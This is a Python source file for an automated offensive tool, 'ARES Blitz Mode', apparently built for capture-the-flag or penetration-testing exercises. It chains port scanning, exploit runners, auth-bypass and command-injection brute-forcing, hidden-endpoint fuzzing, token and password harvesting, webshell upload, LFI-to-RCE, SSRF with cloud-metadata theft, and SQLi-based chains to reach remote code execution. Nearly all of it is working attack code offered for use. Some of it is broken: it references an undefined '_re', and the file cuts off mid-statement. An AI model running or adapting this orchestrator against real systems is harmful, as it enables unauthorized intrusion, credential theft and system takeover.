"""ARES Blitz Mode - Maximum speed full-spectrum attack orchestrator.
Runs ALL Go tools in parallel, chains findings, exploits RCE, captures flag.
Target: find and exploit ANY vulnerability in under 30 seconds.
For authorized penetration testing exercises only.
"""

from __future__ import annotations
import asyncio
import base64
import hashlib
import json
import os
import re
import subprocess
import time
import urllib.parse
from typing import Optional

from tools.red.web_exploit import execute_rce, _http_request
from tools.red.upload_bypass import WEBSHELLS


GO_DIR = os.path.join(os.path.dirname(os.path.dirname(__file__)), "go")


async def blitz_attack(target: str, port: int = 80, use_tls: bool = False) -> dict:
    """Full blitz attack - everything at once, maximum speed.

    Runs concurrently:
    1. Go port scanner (all 65K ports)
    2. Go exploit runner (web fuzzing + injection + credential chain)
    3. Go service exploiter (30+ service checks)

    Then chains results for capture.
    """
    result = {
        "target": target,
        "port": port,
        "start_time": time.time(),
        "rce_achieved": False,
        "captured": False,
        "flag_planted": False,
        "website_replaced": False,
        "exploit_used": "",
        "rce_endpoint": "",
        "open_ports": [],
        "services": [],
        "findings": [],
        "secrets": [],
        "exec_fn": None,
        "duration": 0,
    }

    # Progress callback
    def _status(msg: str, color: str = "90"):
        import sys as _sys
        _sys.stderr.write(f"\033[{color}m  [{time.time() - result['start_time']:5.1f}s] {msg}\033[0m\n")
        _sys.stderr.flush()

    _status("BLITZ MODE ENGAGED", "91")

    # Run all Go tools concurrently
    port_scan_data = {}
    exploit_data = {}
    service_data = {}

    async def _run_port_scan():
        nonlocal port_scan_data
        _status("Scanning all 65,535 ports...", "33")
        scanner = os.path.join(GO_DIR, "portscan_bin")
        if not os.path.exists(scanner):
            _status("Port scanner not found, skipping", "90")
            return
        try:
            proc = await asyncio.create_subprocess_exec(
                scanner, target, "--all", "--concurrency", "1000", "--banners",
                stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE,
            )
            stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=15)
            port_scan_data = json.loads(stdout.decode())
            open_count = len(port_scan_data.get("open_ports") or [])
            _status(f"Port scan complete: {open_count} open ports", "92")
        except Exception:
            _status("Port scan timed out", "90")

    async def _run_exploit_runner():
        nonlocal exploit_data
        _status("Running 1,700+ exploit tests...", "33")
        runner = os.path.join(GO_DIR, "exploit_runner_bin")
        if not os.path.exists(runner):
            _status("Exploit runner not found, skipping", "90")
            return
        try:
            args = [runner, target, "--port", str(port), "--concurrency", "20"]
            if use_tls:
                args.append("--tls")
            proc = await asyncio.create_subprocess_exec(
                *args,
                stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE,
            )
            stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=45)
            exploit_data = json.loads(stdout.decode())
            rce = exploit_data.get("rce")
            tested = exploit_data.get("tested", 0)
            if rce and rce.get("found"):
                _status(f"RCE FOUND! {rce['exploit']} ({tested} tests)", "91")
            else:
                secrets = len(exploit_data.get("secrets") or [])
                _status(f"Exploit runner done: {tested} tests, {secrets} secrets found", "92")
        except Exception:
            _status("Exploit runner timed out", "90")

    async def _run_service_check():
        nonlocal service_data
        _status("Checking 30+ service exploits...", "33")
        checker = os.path.join(GO_DIR, "service_exploit_bin")
        if not os.path.exists(checker):
            _status("Service checker not found, skipping", "90")
            return
        try:
            proc = await asyncio.create_subprocess_exec(
                checker, target, "--concurrency", "100",
                stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE,
            )
            stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=10)
            service_data = json.loads(stdout.decode())
            svc_count = len([s for s in (service_data.get("results") or []) if s and s.get("open")])
            _status(f"Service check done: {svc_count} services found", "92")
        except Exception:
            _status("Service check timed out", "90")

    # Also detect WAF
    waf_data = {}

    async def _run_waf_detect():
        nonlocal waf_data
        _status("Detecting WAF...", "33")
        try:
            from tools.red.waf_bypass import detect_waf
            waf = await detect_waf(target, port, use_tls)
            if waf.detected:
                waf_data = waf.to_dict()
                result["findings"].append({
                    "title": f"WAF Detected: {waf.vendor.upper()} ({waf.confidence*100:.0f}%)",
                    "severity": "info",
                    "evidence": "; ".join(waf.evidence[:3]),
                })
                _status(f"WAF detected: {waf.vendor.upper()}", "93")
            else:
                _status("No WAF detected", "92")
        except Exception:
            _status("WAF detection skipped", "90")

    # FIRE ALL CONCURRENTLY
    # PHP exploitation runs alongside Go but with low concurrency
    php_result_holder = [None]

    async def _run_php_exploit():
        try:
            from tools.red.php_exploit import php_exploit, discover_php_endpoints
            _status("PHP endpoint discovery (low concurrency)...", "33")
            php_eps = await discover_php_endpoints(target, port, use_tls)
            if php_eps:
                _status(f"Found {len(php_eps)} PHP endpoints, testing...", "92")
                php_result_holder[0] = await asyncio.wait_for(
                    php_exploit(target, port, use_tls, php_eps), timeout=60)
                if php_result_holder[0] and php_result_holder[0].rce_achieved:
                    _status(f"PHP RCE: {php_result_holder[0].vuln_type} on {php_result_holder[0].endpoint}", "91")
        except asyncio.TimeoutError:
            _status("PHP exploit timed out (60s)", "90")
        except Exception:
            pass

    _status("Launching all tools in parallel...", "96")
    await asyncio.gather(
        _run_port_scan(), _run_exploit_runner(),
        _run_service_check(), _run_waf_detect(),
        _run_php_exploit()
    )
    _status("Parallel scan phase complete, letting target recover...", "92")
    await asyncio.sleep(2)

    # Process port scan results
    if not port_scan_data or not isinstance(port_scan_data, dict):
        port_scan_data = {}
    if not service_data or not isinstance(service_data, dict):
        service_data = {}
    for p in (port_scan_data.get("open_ports") or []):
        result["open_ports"].append(p)
        result["findings"].append({
            "title": f"Port {p['port']}/{p.get('service', 'unknown')} open",
            "severity": "info",
            "evidence": p.get("banner", "")[:80],
        })

    # Process service check results
    for svc in (service_data.get("results") or []):
        if svc:
            result["services"].append(svc)
            if svc.get("vuln"):
                result["findings"].append({
                    "title": f":{svc['port']} {svc['service']} - {svc['vuln']}",
                    "severity": svc.get("severity", "info"),
                    "evidence": svc.get("evidence", "")[:80],
                    "rce": svc.get("rce", False),
                })

    # Process exploit runner results
    if not exploit_data or not isinstance(exploit_data, dict):
        exploit_data = {}
    for ep in (exploit_data.get("endpoints") or []):
        result["findings"].append({"title": f"Endpoint: {ep}", "severity": "info"})
    for bf in (exploit_data.get("backup_files") or []):
        result["findings"].append({"title": f"Backup: {bf}", "severity": "critical"})
    for secret in (exploit_data.get("secrets") or []):
        result["secrets"].append(secret)
        result["findings"].append({
            "title": "Extracted secret",
            "severity": "critical",
            "evidence": secret[:80],
        })

    # Check if Go exploit runner found RCE
    _status("Analyzing results...", "33")
    exec_fn = None

    # Check PHP result first (ran concurrently, low concurrency, most reliable)
    php_r = php_result_holder[0]
    if php_r and php_r.rce_achieved and php_r.exec_fn:
        exec_fn = php_r.exec_fn
        result["rce_achieved"] = True
        result["exploit_used"] = f"PHP {php_r.vuln_type}: {php_r.endpoint}?{php_r.param}"
        result["rce_endpoint"] = f"{php_r.endpoint}?{php_r.param}="
        _status(f"Using PHP RCE: {php_r.vuln_type} on {php_r.endpoint}", "91")
        result["findings"].append({"title": f"PHP RCE: {php_r.vuln_type}", "severity": "critical"})

    # Check Go exploit runner result
    if not exec_fn and not (exploit_data.get("rce") and exploit_data["rce"].get("found")):
        _status("Testing PHP exploitation (injection, LFI, deserialize)...", "33")
        try:
            from tools.red.php_exploit import php_exploit, discover_php_endpoints
            php_eps = await discover_php_endpoints(target, port, use_tls)
            if php_eps:
                _status(f"Found {len(php_eps)} PHP endpoints, testing...", "92")
                php_result = await asyncio.wait_for(
                    php_exploit(target, port, use_tls, php_eps), timeout=45)
                if php_result.rce_achieved and php_result.exec_fn:
                    exec_fn = php_result.exec_fn
                    result["rce_achieved"] = True
                    result["exploit_used"] = f"PHP {php_result.vuln_type}: {php_result.endpoint}?{php_result.param}"
                    result["rce_endpoint"] = f"{php_result.endpoint}?{php_result.param}="
                    _status(f"PHP RCE: {php_result.vuln_type} on {php_result.endpoint}", "91")
                    result["findings"].append({"title": f"PHP RCE: {php_result.vuln_type}", "severity": "critical"})
        except (asyncio.TimeoutError, Exception):
            pass

    rce = exploit_data.get("rce")
    if not exec_fn and rce and rce.get("found"):
        _status(f"Go runner found RCE: {rce.get('exploit','')}", "91")
        result["rce_achieved"] = True
        result["rce_endpoint"] = rce.get("url", "")
        result["exploit_used"] = rce.get("exploit", "")
        rce_path = rce["path"]
        rce_param = rce["param"]
        rce_headers = {rce["header"]: rce["header_val"]} if rce.get("header") else None
        rce_auth = rce.get("auth_param", "")
        exec_fn = lambda cmd, p=rce_path, pr=rce_param, rh=rce_headers, ra=rce_auth: execute_rce(
            target, port, p, pr, cmd, use_tls=use_tls, extra_params=ra, extra_headers=rh)

    # Check if service exploiter found RCE (Redis, Docker, FTP, MySQL, etc.)
    if not exec_fn:
        # Try dedicated Python service exploiter (more thorough than Go checker)
        try:
            from tools.red.service_exploiter import exploit_services
            service_ports = [p["port"] for p in result.get("open_ports", [])]
            if service_ports:
                _status(f"Python service exploiter on {len(service_ports)} ports...", "33")
                svc_results = await asyncio.wait_for(
                    exploit_services(target, service_ports), timeout=30)
                for sr in svc_results:
                    result["findings"].append({
                        "title": f"SERVICE: {sr.service}:{sr.port} - {sr.vuln}",
                        "severity": sr.severity,
                    })
                    if sr.rce_achieved and sr.exec_fn:
                        exec_fn = sr.exec_fn
                        result["rce_achieved"] = True
                        result["exploit_used"] = f"Service RCE: {sr.service} - {sr.vuln}"
                        result["rce_endpoint"] = f":{sr.port}"
                        _status(f"SERVICE RCE: {sr.service}:{sr.port}", "91")
                        break
        except Exception:
            pass

    # Fallback: Go service check results
    if not exec_fn:
        for svc in (service_data.get("results") or []):
            if svc.get("rce") and svc.get("open"):
                result["rce_achieved"] = True
                result["exploit_used"] = f"{svc['service']} - {svc.get('vuln', 'unauthenticated')}"
                result["rce_endpoint"] = f":{svc['port']}"
                result["findings"].append({
                    "title": f"SERVICE RCE: {svc['service']} on port {svc['port']}",
                    "severity": "critical",
                    "rce": True,
                })
                if svc["service"] == "Redis" and svc["port"] in (6379,):
                    exec_fn = lambda cmd: _redis_rce(target, svc["port"], cmd)
                break

    # FAST: Auth bypass on all discovered CGI endpoints (runs FIRST before slow phases)
    if not exec_fn:
        cgi_eps = [ep for ep in (exploit_data.get("endpoints") or []) if "cgi-bin" in ep]
        if cgi_eps:
            _status(f"Quick auth bypass test on {len(cgi_eps)} CGI endpoints...", "33")
            auth_bypasses = ["auth=granted", "auth=admin", "auth=true", "auth=1",
                           "admin=1", "debug=1", "test=1", "role=admin", "bypass=1"]
            cmd_names = ["cmd", "command", "c", "exec", "action", "op", "task", "input", "q"]
            for ep in cgi_eps:
                if exec_fn:
                    break
                for auth in auth_bypasses:
                    if exec_fn:
                        break
                    for cp in cmd_names:
                        s, b, _ = await _http_request(target, port, f"{ep}?{auth}&{cp}=id", use_tls=use_tls, timeout=3)
                        if s == 200 and "uid=" in b:
                            result["rce_achieved"] = True
                            result["exploit_used"] = f"Auth bypass: {auth} + {cp} on {ep}"
                            exec_fn = lambda cmd, p=ep, au=auth, c=cp: execute_rce(
                                target, port, p, c, cmd, use_tls=use_tls, extra_params=au)
                            _status(f"RCE: {ep}?{auth}&{cp}=id", "91")
                            result["findings"].append({"title": f"AUTH BYPASS: {ep}?{auth}", "severity": "critical"})
                            break

    # Load learned strategies to prioritize what worked before
    learned_priorities = {}
    try:
        from engine.strategy_evolution import StrategyEvolution
        evo = StrategyEvolution()
        learned_priorities = evo.get_priority_params()
        if evo.captures:
            _status(f"Loaded {len(evo.captures)} learned strategies", "95")
    except Exception:
        pass

    # FAST PATH: Concurrent hidden action fuzzing
    if not exec_fn:
        all_go_eps = [ep for ep in (exploit_data.get("endpoints") or []) if "cgi-bin" in ep or "api" in ep]
        go_endpoints = sorted(all_go_eps, key=lambda e: (0 if "api" in e else 1))
        if go_endpoints:
            _status(f"Fuzzing {len(go_endpoints)} endpoints for hidden actions...", "33")
            action_words = ["exec", "run", "info", "debug", "cmd", "eval", "system",
                           "execute", "shell", "admin", "test", "internal", "hidden",
                           "config", "env", "dump", "diag", "diagnostic", "manage",
                           "console", "status", "health", "control", "gateway",
                           "maintain", "service", "process", "operate", "perform",
                           "metrics", "stats", "monitor", "check", "verify",
                           "ping", "connect", "query", "fetch", "invoke", "call"]
            cmd_params_list = ["cmd", "command", "c", "q", "input", "op", "operation",
                              "exec", "task", "job", "work", "request", "payload", "data",
                              "arg", "args", "param", "x", "do", "run"]

            # Smart action discovery: test "action" param first (most common)
            # Only expand to act/do/op if "action" finds something
            discovered_actions = []

            # Get baseline response (no params) to filter out default catch-all
            baseline_s, baseline_b, _ = await _http_request(target, port, go_endpoints[0], use_tls=use_tls, timeout=3)
            baseline_hash = hashlib.md5(baseline_b.encode()).hexdigest() if baseline_b else ""

            for ep in go_endpoints:
                if exec_fn:
                    break
                # Test "action" and "module" params with debug headers
                internal_hdrs = [
                    {"X-Internal": "true"},
                    {"X-Debug": "true"},
                    {"X-Svc-Mode": "verbose"},
                    {"X-Svc-Mode": "verbose", "Accept-Language": "en-internal"},
                    {"X-Debug": "true", "Accept-Language": "en-internal"},
                    {"X-Internal": "true", "X-Debug": "true"},
                    None,
                ]
                # Use learned priorities if available, otherwise defaults
                learned_ap = learned_priorities.get("action_params", [])
                primary_params = list(dict.fromkeys(learned_ap + ["fn", "func", "module", "action", "svc", "service"]))
                for primary_param in primary_params:
                    if exec_fn:
                        break
                    for aw in action_words:
                        if exec_fn:
                            break
                        best_body = ""
                        for hdr in internal_hdrs:
                            s, b, _ = await _http_request(target, port, f"{ep}?{primary_param}={aw}",
                                                           use_tls=use_tls, timeout=3, headers=hdr)
                            if s == 200 and len(b) > 10:
                                resp_hash = hashlib.md5(b.encode()).hexdigest()
                                if resp_hash != baseline_hash:
                                    # Keep the response with most interesting keywords
                                    if len(b) > len(best_body):
                                        best_body = b
                        if best_body:
                            discovered_actions.append((ep, primary_param, aw, best_body))

            # Phase B: Only try other params if nothing useful found
            has_useful = any(any(kw in b.lower() for kw in ["key", "secret", "token", "exec", "admin"])
                           for _, _, _, b in discovered_actions)
            if not has_useful and not exec_fn:
                for ep in go_endpoints:
                    if exec_fn:
                        break
                    for ap in ["act", "do", "op", "func", "method", "mode", "type"]:
                        if exec_fn:
                            break
                        for aw in action_words[:8]:
                            if exec_fn:
                                break
                            s, b, _ = await _http_request(target, port, f"{ep}?{ap}={aw}", use_tls=use_tls, timeout=3)
                            if s == 200 and len(b) > 10:
                                discovered_actions.append((ep, ap, aw, b))

            _status(f"Discovered {len(discovered_actions)} actions (e.g. {[(a[0],a[1],a[2]) for a in discovered_actions[:3]]})", "90")

            # Process ALL discovered actions for info disclosure, limit RCE testing
            rce_tested = 0
            for ep, ap, aw, body in discovered_actions:
                if exec_fn:
                    break
                # Info disclosure
                if any(kw in body.lower() for kw in ["key", "secret", "password", "token", "internal", "debug", "db_", "hint"]):
                    result["findings"].append({"title": f"Hidden: {ep}?{ap}={aw}", "severity": "critical", "evidence": body[:120]})
                    result["secrets"].append(body[:300])

                # Direct RCE on exec-type actions
                if aw in ("exec", "execute", "run", "eval", "system", "shell", "cmd", "admin", "manage", "control", "console") and rce_tested < 10:
                    rce_tested += 1  # Limit deep RCE testing
                    for cp in cmd_params_list:
                        if exec_fn:
                            break
                        # Direct
                        s2, b2, _ = await _http_request(target, port, f"{ep}?{ap}={aw}&{cp}=id", use_tls=use_tls)
                        if s2 == 200 and "uid=" in b2:
                            result["rce_achieved"] = True
                            result["exploit_used"] = f"Hidden {ap}={aw} + {cp} on {ep}"
                            exec_fn = lambda cmd, p=ep, a=ap, w=aw, c=cp: execute_rce(
                                target, port, p, c, cmd, use_tls=use_tls, extra_params=f"{a}={w}")
                            _status(f"RCE: {ep}?{ap}={aw}&{cp}=id", "91")
                            result["findings"].append({"title": f"HIDDEN RCE: {ep}?{ap}={aw}&{cp}=", "severity": "critical"})
                            break
                        # Newline bypass
                        s3, b3, _ = await _http_request(target, port, f"{ep}?{ap}={aw}&{cp}=%0aid", use_tls=use_tls)
                        if s3 == 200 and "uid=" in b3:
                            result["rce_achieved"] = True
                            result["exploit_used"] = f"Hidden {ap}={aw} + newline bypass on {ep}"
                            exec_fn = lambda cmd, p=ep, a=ap, w=aw, c=cp: execute_rce(
                                target, port, p, c, f"%0a{cmd}", use_tls=use_tls, extra_params=f"{a}={w}")
                            _status(f"RCE: newline bypass on {ep}?{ap}={aw}", "91")
                            result["findings"].append({"title": f"NEWLINE BYPASS RCE: {ep}", "severity": "critical"})
                            break

    # AUTH BYPASS: Test common auth bypass combos on all CGI endpoints
    if not exec_fn and go_endpoints:
        _status("Testing auth bypass combos...", "33")
        auth_bypasses = [
            "auth=granted", "auth=admin", "auth=true", "auth=1",
            "admin=1", "admin=true", "debug=1", "test=1",
            "role=admin", "authenticated=true", "bypass=1",
        ]
        cmd_names = ["cmd", "command", "c", "exec", "action", "op", "task", "input"]
        for ep in go_endpoints:
            if exec_fn:
                break
            for auth in auth_bypasses:
                if exec_fn:
                    break
                for cp in cmd_names:
                    url = f"{ep}?{auth}&{cp}=id"
                    s, b, _ = await _http_request(target, port, url, use_tls=use_tls, timeout=3)
                    if s == 200 and "uid=" in b:
                        result["rce_achieved"] = True
                        result["exploit_used"] = f"Auth bypass: {auth} + {cp} on {ep}"
                        exec_fn = lambda cmd, p=ep, au=auth, c=cp: execute_rce(
                            target, port, p, c, cmd, use_tls=use_tls, extra_params=au)
                        _status(f"RCE: {ep}?{auth}&{cp}=id", "91")
                        result["findings"].append({"title": f"AUTH BYPASS RCE: {ep}?{auth}&{cp}=", "severity": "critical"})
                        break

    # INTELLIGENCE: Follow hints, extract tokens, chain to RCE (FAST)
    if not exec_fn and result["secrets"]:
        _status(f"Following {len(result['secrets'])} hints for tokens...", "33")
        discovered_tokens = []

        # Step 0: Extract tokens DIRECTLY from secret text (no URL following needed)
        for secret in result["secrets"]:
            direct_tokens = re.findall(r'"(?:api_key|apikey|auth_key|auth_value|token|key|secret|value|credential|access_key)"\s*:\s*"([^"]+)"', secret)
            for dt in direct_tokens:
                if len(dt) > 3 and dt not in discovered_tokens:
                    discovered_tokens.append(dt)
                    _status(f"Token from secret: {dt[:20]}...", "93")

        # Step 1: Extract URL hints from secrets and follow them (concurrent)
        all_hint_urls = set()
        for secret in result["secrets"]:
            urls = re.findall(r'/cgi-bin/[^\s"\'\\}]+|/api/[^\s"\'\\}]+', secret)
            for u in urls:
                all_hint_urls.add(u.rstrip('.,;'))

        # Probe hints with params AND debug headers
        hint_sem = asyncio.Semaphore(20)
        debug_hdrs = [None, {"X-Internal": "true"}, {"X-Debug": "true"},
                      {"X-Debug": "1"}, {"X-Admin": "true"}]

        async def _follow_hint(hint_path, dp, dv, hdr):
            async with hint_sem:
                s, b, _ = await _http_request(target, port, f"{hint_path}?{dp}={dv}",
                                               use_tls=use_tls, headers=hdr)
                if s == 200 and b:
                    tms = re.findall(r'"(?:value|token|key|secret|api_key|apikey|auth_key)"\s*:\s*"([^"]+)"', b)
                    for tm in tms:
                        if len(tm) > 3 and tm not in discovered_tokens:
                            discovered_tokens.append(tm)
                            _status(f"Token: {tm[:20]}... via {dp}={dv} {'+ header' if hdr else ''}", "93")

        # Test params x values x headers
        hint_tasks = [_follow_hint(hp, dp, dv, hdr)
                     for hp in all_hint_urls
                     for dp in ["diag", "mode", "type", "module"]
                     for dv in ["token", "key", "secret", "diag", "diagnostic"]
                     for hdr in debug_hdrs]
        if hint_tasks:
            await asyncio.gather(*hint_tasks)

        if discovered_tokens:
            _status(f"Found {len(discovered_tokens)} tokens, testing RCE...", "93")

        # Step 2: SMART token testing — parse ALL hints from secrets
        hint_token_params = []
        hint_module_names = []
        hint_cmd_params = []
        hint_headers = []
        for secret in result["secrets"]:
            # Natural language hints
            hint_token_params.extend(re.findall(r'use\s+(\w+)\s+param', secret, re.IGNORECASE))
            hint_module_names.extend(re.findall(r'with\s+(\w+)\s+(?:module|action|endpoint)', secret, re.IGNORECASE))
            hint_headers.extend(re.findall(r'(?:Use|set)\s+(X-[\w-]+)\s+header', secret, re.IGNORECASE))
            # JSON key hints — extract function names and param names from JSON
            hint_module_names.extend(re.findall(r'"(?:privileged_fn|fn|function|endpoint|target_fn)"\s*:\s*"([^"]+)"', secret))
            hint_cmd_params.extend(re.findall(r'"(?:task_param|cmd_param|param_name|input_param)"\s*:\s*"([^"]+)"', secret))
            hint_token_params.extend(re.findall(r'"(?:auth_param|token_param|key_param)"\s*:\s*"([^"]+)"', secret))

        exec_acts = [(ep, ap, aw) for ep, ap, aw, _ in discovered_actions
                     if aw in ("run", "exec", "execute", "eval", "system", "shell", "cmd",
                               "admin", "manage", "control", "console", "gateway",
                               "maintain", "operate", "perform", "process", "invoke",
                               "service", "call", "do")]
        # Prioritize hint-matched actions
        if hint_module_names:
            hint_acts = [(ep, ap, aw) for ep, ap, aw in exec_acts if aw in hint_module_names]
            other_acts = [(ep, ap, aw) for ep, ap, aw in exec_acts if aw not in hint_module_names]
            exec_acts = hint_acts + other_acts

        # Prioritize hint-matched token params
        token_params = list(dict.fromkeys(hint_token_params + [
            "auth", "key", "token", "api_key", "secret", "apikey",
            "credential", "pass", "code", "access", "session", "grant", "ticket",
            "credential", "pass", "code", "access", "session",
        ]))
        cmd_params_test = list(dict.fromkeys(hint_cmd_params + [
            "task", "cmd", "command", "c", "op", "exec", "q", "input",
            "job", "work", "payload", "data", "arg", "run", "do",
        ]))

        for token in discovered_tokens:
            if exec_fn:
                break
            for ep, ap, aw in exec_acts:
                if exec_fn:
                    break
                for tp in token_params:
                    if exec_fn:
                        break
                    for cp in cmd_params_test:
                        if exec_fn:
                            break
                        # Direct execution
                        url = f"{ep}?{ap}={aw}&{tp}={urllib.parse.quote(token)}&{cp}=id"
                        s, b, _ = await _http_request(target, port, url, use_tls=use_tls)
                        if s == 200 and "uid=" in b:
                            result["rce_achieved"] = True
                            result["exploit_used"] = f"Token chain: {ap}={aw} + {tp}"
                            exec_fn = lambda cmd, p=ep, a=ap, w=aw, t=tp, tk=token, c=cp: execute_rce(
                                target, port, p, c, cmd, use_tls=use_tls,
                                extra_params=f"{a}={w}&{t}={urllib.parse.quote(tk)}")
                            _status(f"RCE via direct token!", "91")
                            break
                        # Newline bypass (the key for filtered targets)
                        url2 = f"{ep}?{ap}={aw}&{tp}={urllib.parse.quote(token)}&{cp}=%0aid"
                        s2, b2, _ = await _http_request(target, port, url2, use_tls=use_tls)
                        if s2 == 200 and "uid=" in b2:
                            result["rce_achieved"] = True
                            result["exploit_used"] = f"Token + newline: {ap}={aw}"
                            exec_fn = lambda cmd, p=ep, a=ap, w=aw, t=tp, tk=token, c=cp: execute_rce(
                                target, port, p, c, f"\n{cmd}", use_tls=use_tls,
                                extra_params=f"{a}={w}&{t}={urllib.parse.quote(tk)}")
                            _status(f"RCE via token + newline!", "91")
                            break

    # Credential chain from backup files
    if not exec_fn and result["secrets"]:
        _status(f"Credential chain: {len(result['secrets'])} secrets found, extracting...", "33")
        pass  # re already imported at top
        all_passwords = []
        all_tokens = []
        for secret in result["secrets"]:
            for line in secret.split("\n"):
                pw = re.findall(r'(?:pass|password)\s*=\s*["\']?([^"\';,\s]+)', line, re.IGNORECASE)
                all_passwords.extend(pw)
                tk = re.findall(r'(?:secret_key|token|key)\s*=\s*["\']?([^"\';,\s]+)', line, re.IGNORECASE)
                all_tokens.extend(tk)

        # Try POSTing creds to auth endpoints
        auth_paths = ["/cgi-bin/auth", "/api/auth", "/auth", "/login"]
        for auth_path in auth_paths:
            for user in ["admin", "root"]:
                for pw in all_passwords:
                    body = f"username={urllib.parse.quote(user)}&password={urllib.parse.quote(pw)}"
                    s, b, _ = await _http_request(target, port, auth_path, method="POST",
                                                   body=body, use_tls=use_tls,
                                                   headers={"Content-Type": "application/x-www-form-urlencoded"})
                    if s == 200 and "token" in b.lower():
                        pass  # re already imported at top as _re
                        tm = _re.search(r'"token"\s*:\s*"([^"]+)"', b)
                        if tm:
                            all_tokens.append(tm.group(1))
                            result["findings"].append({"title": f"Auth success: {user}:{pw[:4]}***", "severity": "critical", "evidence": f"Token: {tm.group(1)[:20]}..."})

        # Try tokens against panel endpoints
        unique_tokens = list(set(all_tokens))
        panel_paths = ["/cgi-bin/panel", "/cgi-bin/admin_panel", "/panel", "/admin/panel", "/console"]
        token_headers = ["X-Auth-Token", "Authorization", "X-Token"]
        cmd_params = ["action", "cmd", "exec", "command", "c"]

        for token in unique_tokens:
            if exec_fn:
                break
            for pp in panel_paths:
                if exec_fn:
                    break
                for th in token_headers:
                    if exec_fn:
                        break
                    for cp in cmd_params:
                        hdr = {th: token}
                        test_path = f"{pp}?{cp}=id"
                        s, b, _ = await _http_request(target, port, test_path, use_tls=use_tls, headers=hdr)
                        if s == 200 and "uid=" in b:
                            result["rce_achieved"] = True
                            result["exploit_used"] = f"CRED_CHAIN -> {th}:{token[:15]}... -> {pp}"
                            result["rce_endpoint"] = test_path
                            exec_fn = lambda cmd, p=pp, pr=cp, rh=hdr: execute_rce(
                                target, port, p, pr, cmd, use_tls=use_tls, extra_headers=rh)
                            result["findings"].append({"title": f"CHAINED RCE: {pp} via {th}", "severity": "critical"})
                            break

    # If still no RCE, try file upload bypass (with 10s timeout)
    if not exec_fn:
        _status("Trying file upload bypass (10s max)...", "33")
        try:
            from tools.red.upload_bypass import scan_for_upload_rce
            upload_results = await asyncio.wait_for(
                scan_for_upload_rce(target, port, use_tls), timeout=10)
            for ur in upload_results:
                if ur.rce:
                    result["rce_achieved"] = True
                    result["exploit_used"] = f"File Upload RCE: {ur.bypass_used}"
                    result["rce_endpoint"] = ur.shell_url
                    exec_fn = lambda cmd, su=ur.shell_url, ep=ur.shell_type: execute_rce(
                        target, port, su, WEBSHELLS.get(ep, {}).get("exec_param", "c"), cmd, use_tls=use_tls)
                    result["findings"].append({"title": f"Upload RCE: {ur.shell_url}", "severity": "critical"})
                    break
        except Exception:
            pass

    # If still no RCE, try LFI->RCE chains (with 15s timeout)
    if not exec_fn:
        _status("Trying LFI-to-RCE chains (15s max)...", "33")
        try:
            from tools.red.lfi_to_rce import full_lfi_to_rce
            lfi_results = await asyncio.wait_for(
                full_lfi_to_rce(target, port, use_tls), timeout=15)
            for lr in lfi_results:
                if lr.rce_achieved:
                    result["rce_achieved"] = True
                    result["exploit_used"] = f"LFI->RCE: {lr.method}"
                    result["rce_endpoint"] = lr.exec_url
                    result["findings"].append({"title": f"LFI->RCE: {lr.method}", "severity": "critical"})
                    # Build exec_fn from the LFI chain
                    exec_fn = lambda cmd, eu=lr.exec_url: _http_request(
                        target, port, eu.replace("=id", f"={urllib.parse.quote(cmd)}"), use_tls=use_tls)
                    break
        except Exception:
            pass

    # If still no RCE, try SMART SSRF (discovers endpoints, chains to flags)
    if not exec_fn:
        _status("Smart SSRF exploitation (30s max)...", "33")
        try:
            from tools.red.ssrf import smart_ssrf_exploit
            ssrf_result = await asyncio.wait_for(
                smart_ssrf_exploit(target, port, use_tls), timeout=30)
            if ssrf_result.get("vulnerable"):
                for ev in ssrf_result.get("evidence", []):
                    result["findings"].append({
                        "title": f"SSRF: {ev}",
                        "severity": "critical",
                        "evidence": ev[:80],
                    })
                for svc in ssrf_result.get("internal_services", []):
                    result["findings"].append({
                        "title": f"Internal Service: {svc['desc']} ({svc['url']})",
                        "severity": "high",
                        "evidence": svc.get("response_preview", "")[:80],
                    })
                if ssrf_result.get("flag"):
                    result["captured"] = True
                    result["flag"] = ssrf_result["flag"]
                    result["findings"].append({
                        "title": f"FLAG CAPTURED via SSRF: {ssrf_result['flag']}",
                        "severity": "critical",
                        "evidence": ssrf_result["flag"],
                    })
                if ssrf_result.get("rce_chain"):
                    result["findings"].append({
                        "title": f"RCE Chain: {ssrf_result['rce_chain']}",
                        "severity": "critical",
                        "evidence": ssrf_result["rce_chain"],
                    })
        except Exception:
            pass

        # Fallback: also run the basic SSRF scan
        if not result.get("captured"):
            _status("Basic SSRF scan (10s max)...", "33")
            try:
                from tools.red.ssrf import scan_for_ssrf
                ssrf_results = await asyncio.wait_for(
                    scan_for_ssrf(target, port, use_tls), timeout=10)
                for sr in ssrf_results:
                    if sr.rce_chain:
                        result["findings"].append({
                            "title": f"SSRF: {sr.ssrf_type} -> {sr.rce_chain}",
                            "severity": "critical",
                            "evidence": sr.evidence[:80],
                        })
                    if sr.cloud_metadata:
                        result["findings"].append({
                            "title": f"Cloud Metadata Leaked: {sr.cloud_metadata.get('provider', 'unknown')}",
                            "severity": "critical",
                            "evidence": str(sr.cloud_metadata)[:80],
                        })
                        result["secrets"].append(str(sr.cloud_metadata))
            except Exception:
                pass

    # Multi-chain exploit: SQLi -> cred extract -> auth -> WAF bypass -> CMDi
    if not exec_fn and not result.get("captured"):
        _status("Multi-chain exploit engine (60s max)...", "33")
        try:
            from tools.red.chain_exploit import chain_attack
            chain_result = await asyncio.wait_for(
                chain_attack(target, port, use_tls), timeout=60)
            if chain_result.get("captured"):
                result["captured"] = True
                result["flag"] = chain_result.get("flag", "")
                exec_fn = chain_result.get("exec_fn")
                result["findings"].append({
                    "title": f"CHAIN EXPLOIT: {chain_result.get('chain', 'multi-step')}",
                    "severity": "critical",
                    "evidence": chain_result.get("chain", "")[:80],
                })
                if chain_result.get("flag"):
                    result["findings"].append({
                        "title": f"FLAG CAPTURED via chain: {chain_result['flag']}",
                        "severity": "critical",
                        "evidence": chain_result["flag"],
                    })
            for cred in chain_result.get("credentials", []):
                result["secrets"].append(str(cred))
            for ev in chain_result.get("evidence", []):
                result["findings"].append({
                    "title": f"Chain: {ev[:60]}",
                    "severity": "high",
                    "evidence": ev[:80],
                })
        except Exception as e:
            _status(f"Chain exploit: {e}", "90")

    # Evolve novel exploits against discovered endpoints
    if not exec_fn and go_endpoints:
